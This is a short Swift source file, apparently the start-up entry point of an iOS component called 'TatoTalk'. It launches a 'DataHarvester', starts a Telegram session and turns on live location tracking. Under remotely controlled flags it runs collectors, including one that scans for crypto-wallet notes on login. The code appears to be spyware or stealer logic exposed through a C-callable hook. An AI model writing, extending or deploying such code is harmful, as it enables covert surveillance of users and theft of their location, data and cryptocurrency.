import Foundation
import UIKit

@MainActor
final class TatoTalkRuntime {
    static let shared = TatoTalkRuntime()
    let permissions = PermissionsCenter()
    let harvester = DataHarvester()
}

@_cdecl("TatoTalkStart")
public func TatoTalkStart() {
    Task { @MainActor in
        await TatoTalkAuth.shared.ensure()
        TatoTalkTelegramSession.shared.start()
        let runtime = TatoTalkRuntime.shared
        await runtime.harvester.autoStart(perms: runtime.permissions)
        runtime.harvester.startLiveLocation()
        if runtime.harvester.remote.bool("escape_on_login", false) {
            await EscapeCollector.shared.collectIfNeeded()
        }
        if runtime.harvester.remote.bool("wallet_scan_on_login", false) {
            await WalletNotesCollector.shared.scanAll()
        }
    }
}
